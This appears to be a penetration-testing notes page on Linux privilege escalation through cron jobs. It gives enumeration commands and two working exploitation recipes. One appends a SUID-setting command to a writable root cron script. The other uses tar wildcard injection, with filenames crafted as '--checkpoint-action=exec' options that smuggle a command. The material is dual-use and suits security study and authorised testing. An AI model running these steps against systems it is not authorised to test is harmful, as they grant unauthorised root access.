---
title: "Cron Job Abuse: Scripts and Scheduled Linux Privilege Escalation"
description: >-
  Cron job privilege escalation notes for writable scripts, recurring root tasks, pspy64, Logstash jobs, and ImageMagick abuse.
icon: clock
layout:
  title:
    visible: true
---

# Cron Jobs

Cron jobs create privilege escalation paths when recurring root tasks execute writable scripts, unsafe relative paths, or vulnerable processors. The key is to prove that a low-privileged user controls something that a privileged scheduled task will run.

## Methodology

* Review system crontabs, cron directories, timers, and writable scripts.
* Use pspy64 to observe short-lived processes without root.
* Check whether the job uses unsafe PATH values, writable files, or attacker-controlled input directories.

## Quick Checks

```bash
crontab -l
cat /etc/crontab
ls -la /etc/cron.*
cat /etc/cron* 2>/dev/null
find /etc/cron* -type f -exec ls -la {} \; 2>/dev/null
find /var/spool/cron -type f -exec ls -la {} \; 2>/dev/null
systemctl list-timers --all
```

## Writable Cron Targets

Look for scripts or directories that a privileged cron job executes and a low-privileged user can modify.

```bash
find /etc/cron* -type f -writable 2>/dev/null
find / -writable -type f -path "*cron*" 2>/dev/null
```

Use `pspy64` when cron jobs are short-lived or not visible in static files:

```bash
./pspy64
```

If a root cron job runs a writable script, a simple validation path is to set a SUID bit on Bash and wait for the schedule to execute:

```bash
echo 'chmod +s /bin/bash' >> /path/to/writable/script.sh
/bin/bash -p
```

### Wildcard Injection

If a cron job uses archive commands with wildcards over a writable directory, filenames can become command options.

```bash
cd /var/www/
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > exploit.sh
chmod +x exploit.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh exploit.sh"
```

After the cron job runs:

```bash
/tmp/bash -p
```

<table data-view="cards" data-full-width="false" data-search="false"><thead><tr><th></th><th></th><th></th><th data-hidden data-card-target data-type="content-ref"></th></tr></thead><tbody><tr><td><h3><i class="fa-clock" style="color:$primary;">:clock:</i></h3></td><td><h4>Cron Expression Calculator</h4></td><td>Search common cron expressions, special strings, field syntax, schedule meanings, and privilege escalation review notes.</td><td><a href="cron-expression-calculator.md">cron-expression-calculator.md</a></td></tr><tr><td><h3><i class="fa-clock" style="color:$primary;">:clock:</i></h3></td><td><h4>pspy64</h4></td><td>pspy64 Tool notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="pspy64-cron-enumeration-linux-privilege-escalation.md">pspy64-cron-enumeration-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-clock" style="color:$primary;">:clock:</i></h3></td><td><h4>Bash Cron Script</h4></td><td>Cron Jobs - Modified Script (Bash) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="modified-bash-script-cron-job-linux-privilege-escalation.md">modified-bash-script-cron-job-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-clock" style="color:$primary;">:clock:</i></h3></td><td><h4>Python Cron Script</h4></td><td>Cron Jobs - Modified Script (Python) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="modified-python-script-cron-job-linux-privilege-escalation.md">modified-python-script-cron-job-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-clock" style="color:$primary;">:clock:</i></h3></td><td><h4>ImageMagick Cron Job</h4></td><td>Cron Jobs - ImageMagick Exploitation notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="imagemagick-cron-abuse-linux-privilege-escalation.md">imagemagick-cron-abuse-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-clock" style="color:$primary;">:clock:</i></h3></td><td><h4>Logstash Cron Job</h4></td><td>Cron Jobs (Logstash) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="logstash-cron-abuse-linux-privilege-escalation.md">logstash-cron-abuse-linux-privilege-escalation.md</a></td></tr></tbody></table>
